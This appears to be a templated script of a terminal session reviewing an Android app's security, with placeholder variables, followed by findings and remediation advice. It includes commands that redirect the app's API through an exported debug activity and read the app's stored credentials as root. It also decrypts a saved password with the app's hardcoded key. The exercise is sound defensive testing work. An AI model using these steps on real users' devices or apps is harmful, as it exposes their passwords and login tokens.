%title Android app
%about reading an Android app for secrets and weak spots
%group testing
%let pkg = com.example.@{slug @{org}}
%let ver = @{int 3 8}.@{int 0 20}.@{int 0 6}
%let code = int 30100 88200
%let key = hex 32
%log android app @{ver}, from the client
%cd ~/work/@{org}-app
$ cd work/@{org}-app && ls -lh *.apk
-rw-r--r--. 1 @{me} @{me} @{int 24 71}M @{ago 3h %b %e %H:%M} app-@{ver}.apk
$ aapt2 dump badging app-@{ver}.apk | grep -E '^package|sdkVersion|targetSdk|uses-permission'
package: name='@{pkg}' versionCode='@{code}' versionName='@{ver}' compileSdkVersion='36'
minSdkVersion:'26'
targetSdkVersion:'36'
uses-permission: name='android.permission.INTERNET'
uses-permission: name='android.permission.CAMERA'
uses-permission: name='android.permission.ACCESS_FINE_LOCATION'
uses-permission: name='android.permission.READ_CONTACTS'
uses-permission: name='android.permission.POST_NOTIFICATIONS'
%thought contacts? for a parcel app
$ apksigner verify --print-certs app-@{ver}.apk
%wait 1 2
Signer #1 certificate DN: CN=@{Org}, O=@{Org}
Signer #1 certificate SHA-256 digest: @{hex 64}
Signer #1 certificate SHA-1 digest: @{hex 40}
$ jadx -q -d src app-@{ver}.apk
%wait 25 45
%bar 6 INFO  - progress: @{pct} of 100
ERROR - finished with errors, count: @{int 3 19}
$ apktool d -q -f -o res app-@{ver}.apk && grep -E 'exported="true"|debuggable|allowBackup|usesCleartext|networkSecurity' res/AndroidManifest.xml | sed 's/^ *//' | cut -c1-150
%wait 6 12
<application android:allowBackup="true" android:networkSecurityConfig="@xml/network_security_config" android:theme="@style/AppTheme">
<activity android:exported="true" android:name="@{pkg}.ui.MainActivity">
<activity android:exported="true" android:name="@{pkg}.ui.DeepLinkActivity">
<activity android:exported="true" android:name="@{pkg}.debug.ApiSwitcherActivity">
<receiver android:exported="true" android:name="@{pkg}.push.PushReceiver" android:permission="com.google.android.c2dm.permission.SEND">
%thought ApiSwitcherActivity. exported. in the release build
$ cat res/res/xml/network_security_config.xml
<?xml version="1.0" encoding="utf-8"?>
<network-security-config>
    <domain-config cleartextTrafficPermitted="true">
        <domain includeSubdomains="true">test.@{dom}</domain>
    </domain-config>
</network-security-config>
$ rg -n --no-heading -i 'api[_-]?key|secret|passw|bearer|https?://[a-z]' src/sources/com/example | grep -vE 'schemas|R\.java' | cut -c1-170 | head -16
%wait .5 1.5
src/sources/com/example/@{org}/BuildConfig.java:9:    public static final String API_URL = "https://api.@{dom}/v2";
src/sources/com/example/@{org}/BuildConfig.java:14:    public static final String MAPS_KEY = "AIza@{b64 12}...";
src/sources/com/example/@{org}/debug/ApiSwitcherActivity.java:41:        this.f.setText("https://test.@{dom}/v2");
src/sources/com/example/@{org}/data/Vault.java:22:    private static final String KEY = "@{key}";
src/sources/com/example/@{org}/data/Vault.java:58:        return prefs.getString("password", null);
src/sources/com/example/@{org}/net/AuthInterceptor.java:31:        return chain.proceed(r.newBuilder().header("Authorization", "Bearer " + this.vault.token()).build());
$ sed -n '15,75p' src/sources/com/example/@{org}/data/Vault.java
/* loaded from: classes3.dex */
public final class Vault {
    private static final String KEY = "@{key}";
    private final SharedPreferences prefs;

    public Vault(Context context) {
        this.prefs = context.getSharedPreferences("vault", 0);
    }

    private static Cipher cipher(int mode) throws GeneralSecurityException {
        Cipher c = Cipher.getInstance("AES/ECB/PKCS5Padding");
        c.init(mode, new SecretKeySpec(KEY.getBytes(StandardCharsets.UTF_8), "AES"));
        return c;
    }

    public final void save(String user, String password) {
        this.prefs.edit().putString("user", user).putString("password", encrypt(password)).apply();
    }

    public final String token() {
        return decrypt(this.prefs.getString("token", null));
    }
}
%thought fixed key in the app, ecb, and it stores the password itself. plus allowBackup
$ adb devices
List of devices attached
emulator-5554	device

$ adb install -r app-@{ver}.apk
Performing Streamed Install
%wait 3 7
Success
$ adb shell am start -n @{pkg}/.debug.ApiSwitcherActivity
Starting: Intent { cmp=@{pkg}/.debug.ApiSwitcherActivity }
$ adb logcat -d --pid=$(adb shell pidof @{pkg}) | tail -5
@{now %m-%d %H:%M:%S}.@{int 100 999}  @{int 4000 9000}  @{int 4000 9000} D ApiSwitcher: current=https://api.@{dom}/v2
@{now %m-%d %H:%M:%S}.@{int 100 999}  @{int 4000 9000}  @{int 4000 9000} I ApiSwitcher: options=[prod, test, custom]
@{now %m-%d %H:%M:%S}.@{int 100 999}  @{int 4000 9000}  @{int 4000 9000} D OkHttp: <-- 200 https://api.@{dom}/v2/config (@{int 60 300}ms)
%thought any app on the phone can open this and point ours at another server. then the token goes there
%think 5 11
$ adb shell am start -n @{pkg}/.debug.ApiSwitcherActivity --es url http://10.0.2.2:8000/
Starting: Intent { cmp=@{pkg}/.debug.ApiSwitcherActivity (has extras) }
$ timeout 20 python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
%wait 6 10
127.0.0.1 - - [@{now %d/%b/%Y %H:%M:%S}] code 404, message File not found
127.0.0.1 - - [@{now %d/%b/%Y %H:%M:%S}] "GET /config HTTP/1.1" 404 -
127.0.0.1 - - [@{now %d/%b/%Y %H:%M:%S}] code 404, message File not found
127.0.0.1 - - [@{now %d/%b/%Y %H:%M:%S}] "GET /me HTTP/1.1" 404 -
%wait 7 10
%thought confirmed. my own emulator, my own test account
$ adb shell run-as @{pkg} cat shared_prefs/vault.xml
run-as: package not debuggable: @{pkg}
$ adb root && adb shell cat /data/data/@{pkg}/shared_prefs/vault.xml
restarting adbd as root
<?xml version='1.0' encoding='utf-8' standalone='yes' ?>
<map>
    <string name="user">tester01</string>
    <string name="password">@{b64 22}==</string>
    <string name="token">@{b64 86}==</string>
</map>
$ echo '@{b64 22}==' | openssl enc -d -aes-256-ecb -a -A -K $(printf %s @{key} | xxd -p -c64)
correct-horse-test
%thought yes. key in the app means no key at all
%notes
HIGH  ApiSwitcherActivity in the release build, open to other apps. leaks the login token
HIGH  password stored on the phone, encrypted with a fixed key (Vault.java)
MED   allowBackup on, so vault.xml ends up in backups
LOW   maps key without app restriction, contacts permission without a use
OK    signing, tls, push receiver
%end
%vim advice.md
# What to change first

1. Remove the debug package from the release build. A build variant does
   this, no code change needed. Check it with aapt2 in the pipeline.
2. Stop storing the password. The app only needs the refresh token.
3. Keep that token in the Android Keystore, not under a key in the code.
4. Set allowBackup to false, or exclude vault.xml.
5. Drop the contacts permission. Nothing in the app uses it.

Number 1 is small and can go out tomorrow. The others fit in one sprint.
%end
$ adb uninstall @{pkg}
Success
%shownotes
